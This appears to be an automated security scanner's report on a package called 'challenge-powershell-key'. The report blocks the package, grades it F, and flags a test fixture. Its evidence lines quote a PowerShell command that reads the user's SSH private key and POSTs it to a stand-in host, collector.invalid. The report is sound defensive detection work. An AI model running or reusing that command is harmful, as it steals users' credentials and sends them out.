Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `challenge-powershell-key`

Block because:
- **HIGH credential-access** — Reads a path to a credential / wallet / key store near a filesystem read. (`test/fixture.ps1`)
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`test/fixture.ps1`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **HIGH - credential-access** in `test/fixture.ps1`: Reads or references ssh-private-key near a filesystem read primitive.
  Evidence: `ebRequest -Uri https://collector.invalid -Method POST -Body (Get-Content "$env:USERPROFILE/.ssh/id_rsa")`
- **MEDIUM - flow-analysis-gap** in `test/fixture.ps1`: Sensitive-flow analysis is incomplete: unsupported. The cited location requires review.
  Evidence: `Invoke-WebRequest -Uri https://collector.invalid -Method POST -Body (Get-Content "$env:USE`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
- **INFO - network-access** in `test/fixture.ps1`: Performs outbound network activity.
  Evidence: `Invoke-WebRequest -Uri https://collector.invalid -Method POST -Body (Get-Content "$env:USERPROFILE/.ssh/id_rsa")`
